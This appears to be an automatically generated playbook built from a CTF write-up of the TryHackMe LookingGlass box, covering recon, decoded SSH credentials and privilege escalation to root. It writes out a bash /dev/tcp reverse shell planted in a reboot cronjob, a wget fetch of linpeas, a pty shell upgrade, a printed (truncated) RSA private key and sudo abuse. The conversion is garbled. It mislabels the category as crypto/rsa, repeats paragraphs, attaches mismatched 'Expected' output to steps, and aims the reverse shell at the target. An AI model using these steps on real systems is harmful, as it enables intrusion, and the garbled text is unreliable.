# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDF2A752922A5736`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/LookingGlass/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/LookingGlass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -oN init.nmap Given the history of the Alice boxes, this is probably a hint that the port is higher. Thus, we should be doing a binary search on open ports Strangely, our max port seems to be 14000, but still tells us to go Higher. I figured out after a while that the Higher and Lower responses were switched This script uses a binary search to find the port:

## Concept

nmap -sC -sV {target_ip} -oN init.nmap Given the history of the Alice boxes, this is probably a hint that the port is higher. Thus, we should be doing a binary search on open ports Strangely, our max port seems to be 14000, but still tells us to go Higher. I figured out after a while that the Higher and Lower responses were switched This script uses a binary search to find the port:

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- ssh
- ssh (command 2)
- ssh (command 3)

## Tools

nmap, wget, netcat, python, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap Given the history of the Alice boxes, this is probably a hint that the port is higher. Thus, we should be doing a binary search on open ports Strangely, our max port seems to be 14000, but still tells us to go Higher. I figured out after a while that the Higher and Lower responses were switched This script uses a binary search to find the port:

```python3
#!/bin/python3
import os

ip = '{target_ip}'

lo = 9000

hi = 14000

s = ""

while hi - lo > 1 :
	mid =  (hi + lo)//2
	print(f'Trying port {mid}')
	s = os.popen(f'ssh {ip} -p {mid} -oStrictHostKeyChecking=no $h uptime').read().rstrip()
	if s == "Lower":
		lo = mid
	elif s == "Higher":
		hi = mid
	else:
		print(s)
		print(f"Found the port!!! {mid}")
		break
```

**Expected:** Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-27 01:17 EDT
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 916 closed ports
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 3f:15:19:70:35:fd:dd:0d:07:a0:50:a3:7d:fa:10:a0 (RSA)
|   256 a8:67:5c:52:77:02:41:d7:90:e7:ed:32:d2:01:d9:65 (ECDSA)
|_  256 26:92:59:2d:5e:25:90:89:09:f5:e5:e0:33:81:77:6a (ED25519)
9000/tcp  open  ssh        Dropbear sshd (protocol 2.0)
| ssh-hostkey: 
|_  2048 ff:f4:db:79:a9:bc:b8:8a:d4:3f:56:c2:cf:cb:7d:11 (RSA)
9001/tcp  open  ssh        Dropbear sshd (protocol 2.0)
| ssh-hostkey: 
|_  2048 ff:f4:db:79:a9:bc:b8:8a:d4:3f:56:c2:cf:cb:7d:11 (RSA)
9002/tcp  open  ssh        Dropbear sshd (protocol 2.0)
| ssh-hostkey: 
|_  2048 ff:f4:db:79:a9:bc:b8:8a:d4:3f:56:c2:cf:cb:7d:11 (RSA)
9003/tcp  open  ssh        Dropbear sshd (protocol 2.0)
| ssh-hostkey: 
|_  2048 ff:f4:db:79:a9:bc:b8:8a:d4:

### analysis: ssh

ssh {target_ip} -p 11459 -oStrictHostKeyChecking=no $h uptime gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@{target_ip} cat user.txt gives us }<REDACTED_HASH>{mht, which looks like a backwards flag We can reverse that in python:

Documented artifact:
You've found the real service.
Solve the challenge to get access to the box
Jabberwocky
'Mdes mgplmmz, cvs alv lsmtsn aowil
Fqs ncix hrd rxtbmi bp bwl arul;
Elw bpmtc pgzt alv uvvordcet,
Egf bwl qffl vaewz ovxztiql.

'Fvphve ewl Jbfugzlvgb, ff woy!
Ioe kepu bwhx sbai, tst jlbal vppa grmjl!
Bplhrf xag Rjinlu imro, pud tlnp
Bwl jintmofh Iaohxtachxta!'

Oi tzdr hjw oqzehp jpvvd tc oaoh:
Eqvv amdx ale xpuxpqx hwt oi jhbkhe--
Hv rfwmgl wl fp moi Tfbaun xkgm,
Puh jmvsd lloimi bp bwvyxaa.

Eno pz io yyhqho xyhbkhe wl sushf,
Bwl Nruiirhdjk, xmmj mnlw fy mpaxt,
Jani pjqumpzgn xhcdbgi xag bjskvr dsoo,
Pud cykdttk ej ba gaxt!

Vnf, xpq! Wcl, xnh! Hrd ewyovka cvs alihbkh
Ewl vpvict qseux dine huidoxt-achgb!
Al peqi pt eitf, ick azmo mtd wlae
Lx ymca krebqpsxug cevm.

'Ick lrla xhzj zlbmg vpt Qesulvwzrr?
Cpqx vw bf eifz, qy mthmjwa dwn!
V jitinofh kaz! Gtntdvl! Ttspaj!'
Wl ciskvttk me apw jzn.

'Awbw utqasmx, tuh tst zljxaa bdcij
Wph gjgl aoh zkuqsi zg ale hpie;
Bpe oqbzc nxyi tst iosszqdtz,
Eew ale xdte semja dbxxkhfe.
Jdbr tivtmi pw sxderpIoeKe

**Expected:** gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@10.

### analysis: ssh (command 2)

ssh {target_ip} -p 11459 -oStrictHostKeyChecking=no $h uptime gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@{target_ip} cat user.txt gives us }<REDACTED_HASH>{mht, which looks like a backwards flag We can reverse that in python:

Documented artifact:
'Twas brillig, and the slithy toves
Did gyre and gimble in the wabe;
All mimsy were the borogoves,
And the mome raths outgrabe.

'Beware the Jabberwock, my son!
The jaws that bite, the claws that catch!
Beware the Jubjub bird, and shun
The frumious Bandersnatch!'

He took his vorpal sword in hand:
Long time the manxome foe he sought--
So rested he by the Tumtum tree,
And stood awhile in thought.

And as in uffish thought he stood,
The Jabberwock, with eyes of flame,
Came whiffling through the tulgey wood,
And burbled as it came!

One, two! One, two! And through and through
The vorpal blade went snicker-snack!
He left it dead, and with its head
He went galumphing back.

'And hast thou slain the Jabberwock?
Come to my arms, my beamish boy!
O frabjous day! Callooh! Callay!'
He chortled in his joy.

'Twas brillig, and the slithy toves
Did gyre and gimble in the wabe;
All mimsy were the borogoves,
And the mome raths outgrabe.
Your secret is bewareTheJabberwock

**Expected:** gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@10.

### analysis: ssh (command 3)

ssh {target_ip} -p 11459 -oStrictHostKeyChecking=no $h uptime gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@{target_ip} cat user.txt gives us }<REDACTED_HASH>{mht, which looks like a backwards flag We can reverse that in python:

```python3
with open('user.txt') as fin:
	print(fin.read().rstrip()[::-1])
```

**Expected:** gives us the following response: Plugging that into a decoder, we get the following: When entering this, we get an ouput of jabberwock:BalladTearsCertainChecking This is the ssh username and password for one user We can log in with ssh jaberwock@10.

### analysis: tweedledum

We can use python3 -m http.server 80 locally and wget http://{target_ip}/linpeas.sh remotely to get linpeas on the machine. Running it, we can see a cronjob that runs the twasBrillig.sh script on reboot as tweedledum: This is important because sudo -l shows us that we can aleady reboot: twasBrillig.sh: Now we can run nc -lvnp 1337 locally and sudo /sbin/reboot remotely to get a shell as tweedledum

Documented artifact:
Matching Defaults entries for jabberwock on looking-glass:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jabberwock may run the following commands on looking-glass:
    (root) NOPASSWD: /sbin/reboot

**Expected:** @reboot tweedledum bash /home/jabberwock/twasBrillig.sh

### analysis: tweedledum (command 2)

We can use python3 -m http.server 80 locally and wget http://{target_ip}/linpeas.sh remotely to get linpeas on the machine. Running it, we can see a cronjob that runs the twasBrillig.sh script on reboot as tweedledum: This is important because sudo -l shows us that we can aleady reboot: twasBrillig.sh: Now we can run nc -lvnp 1337 locally and sudo /sbin/reboot remotely to get a shell as tweedledum

```bash
bash -i >& /dev/tcp/{target_ip}/1337 0>&1
```

**Expected:** @reboot tweedledum bash /home/jabberwock/twasBrillig.sh

### analysis: tweedledee

In the /home/tweedledum directory, a file called humptydumpty.txt contains the following: sudu -l gives the following: We can run sudo -u tweedledee /bin/bash and get the tweedledee user

Documented artifact:
Üÿõë@B?ZLÐ¨×í9ÿl¹hhõvk@ˆ¹éia¹?v’Ã­5@»€<:îfÍˆ‡24ênqCÀ­×?ô1í?(9;ÆNÁ\»
&°J¦·dœ<È_#°^Ñ^6$?¸áVÑìÜÁEcuøÊé”ÃeI |Œ#´sÝ@O?úQýI«öwÖ£]!Œ_õc:ìž¿Ü]IVAoWö?¹wm}ßEœšÕ°áÖ¬aâ{ïµéŸÖ$Fgv×ÊÎõDÐ?^ˆH˜Ú(qQÐåoÆ)'s`=
j«½Ö*ïrBØ?
the password is zyxwvutsrqponmlk?

**Expected:** dcfff5eb40423f055a4cd0a8d7ed39ff6cb9816868f5766b4088b9e9906961b9
7692c3ad3540bb803c020b3aee66cd8887123234ea0c6e7143c0add73ff431ed
28391d3bc64ec15cbb090426b04aa6b7649c3cc85f11230bb0105e02d15e3624
b808e156d18d1cecdcc1456375f8cae994c36549a07c8c2315b473dd9d7f404f
fa51fd49abf67705d6a35d18218c115ff5633aec1f9ebfdc9d5d4956416f57f6
b9776d7ddf459c9ad5b0e1d6ac61e27befb5e99fd62446677600d7cacef544d0
5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
7468652070617373776f7264206973207a797877767574737271706f6e6d6c6b

### analysis: tweedledee (command 2)

In the /home/tweedledum directory, a file called humptydumpty.txt contains the following: sudu -l gives the following: We can run sudo -u tweedledee /bin/bash and get the tweedledee user

Documented artifact:
Matching Defaults entries for tweedledum on looking-glass:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User tweedledum may run the following commands on looking-glass:
    (tweedledee) NOPASSWD: /bin/bash

**Expected:** dcfff5eb40423f055a4cd0a8d7ed39ff6cb9816868f5766b4088b9e9906961b9
7692c3ad3540bb803c020b3aee66cd8887123234ea0c6e7143c0add73ff431ed
28391d3bc64ec15cbb090426b04aa6b7649c3cc85f11230bb0105e02d15e3624
b808e156d18d1cecdcc1456375f8cae994c36549a07c8c2315b473dd9d7f404f
fa51fd49abf67705d6a35d18218c115ff5633aec1f9ebfdc9d5d4956416f57f6
b9776d7ddf459c9ad5b0e1d6ac61e27befb5e99fd62446677600d7cacef544d0
5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
7468652070617373776f7264206973207a797877767574737271706f6e6d6c6b

### exfiltration: humptydumpty

Both the tweedledee and tweedledum users have the humptydumpty password Running su humptydumpty gives us su: must be run from a terminal Thus, we can get an interactive shell with the following steps:

Documented artifact:
1. python3 -c 'import pty;pty.spawn("/bin/bash")'
2. CTRL + Z 
3. stty raw -echo
4. fg

### analysis: alice

After a lot of searching, I found that I was able to read the private ssh key of the alice with cat /home/alice/.ssh/id_rsa: alice.key

Documented artifact:
-----BEGIN RSA PRIVATE KEY-----
MIIEpgIBAAKCAQEAxmPncAXisNjbU2xizft4aYPqmfXm1735FPlGf4j9ExZhlmmD
NIRchPaFUqJXQZi5ryQH6YxZP5IIJXENK+a4WoRDyPoyGK/63rXTn/IWWKQka9tQ
2xrdnyxdwbtiKP1L4bq/4vU3OUcA+aYHxqhyq39arpeceHVit+jVPriHiCA73k7g
HCgpkwWczNa5MMGo+1Cg4ifzffv4uhPkxBLLl3f4rBf84RmuKEEy6bYZ+/WOEgHl
fks5ngFniW7x2R3vyq7xyDrwiXEjfW4yYe+kLiGZyyk1ia7HGhNKpIRufPdJdT+r
NGrjYFLjhzeWYBmHx7JkhkEUFIVx6ZV1y+gihQIDAQABAoIBAQDAhIA5kCyMqtQj
X2F+O9J8qjvFzf+GSl7lAIVuC5Ryqlxm5tsg4nUZvlRgfRMpn7hJAjD/bWfKLb7j
/pHmkU1C4WkaJdjpZhSPfGjxpK4UtKx3Uetjw+1eomIVNu6pkivJ0DyXVJiTZ5jF
ql2PZTVpwPtRw+RebKMwjqwo4k77Q30r8Kxr4UfX2hLHtHT8tsjqBUWrb/jlMHQO
zmU73tuPVQSESgeUP2jOlv7q5toEYieoA+7ULpGDwDn8PxQjCF/2QUa2jFalixsK
WfEcmTnIQDyOFWCbmgOvik4Lzk/rDGn9VjcYFxOpuj3XH2l8QDQ+GO+5BBg38+aJ
cUINwh4BAoGBAPdctuVRoAkFpyEofZxQFqPqw3LZyviKena/HyWLxXWHxG6ji7aW
DmtVXjjQOwcjOLuDkT4QQvCJVrGbdBVGOFLoWZzLpYGJchxmlR+RHCb40pZjBgr5
8bjJlQcp6pplBRCF/OsG5ugpCiJsS6uA6CWWXe6WC7r7V94r5wzzJpWBAoGBAM1R
aCg1/2UxIOqxtAfQ+WDxqQQuq3szvrhep22McIUe83dh+hUibaPqR1nYy1sAAhgy
wJohLchlq4E1LhUmTZZquBwviU73fNRbID5pfn4LKL6/yiF/GWd+Zv+t9n9DDWKi
WgT9aG7N+TP/yimYniR2ePu/xKIjWX/uSs3rSLcFAoGBAOxvcFpM5Pz6rD8jZrzs
SFexY9P5nOpn4ppyICFRMhIfDYD7TeXeFDY/yOnhDyrJXcbOARwjivhDLdxhzFk

### analysis: root

Looking at the sudoers file for the alice user with cat /etc/sudoers.d/alice, we see the following: alice ssalg-gnikool = (root) NOPASSWD: /bin/bash This means alice can run /bin/bash as root using the ssalg-gnikool host Thus, running sudo -h ssalg-gnikool /bin/bash gives us root cat /root/root.txt gives us }<REDACTED_HASH>{mht, which looks like a backwards flag. We can reverse that in python:

```python3
with open('root.txt') as fin:
        print(fin.read().rstrip()[::-1])
```

**Expected:** we see the following: alice ssalg-gnikool = (root) NOPASSWD: /bin/bash This means alice can run /bin/bash as root using the ssalg-gnikool host Thus, running sudo -h ssalg-gnikool /bin/bash gives us root cat /root/root.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/LookingGlass/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/LookingGlass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
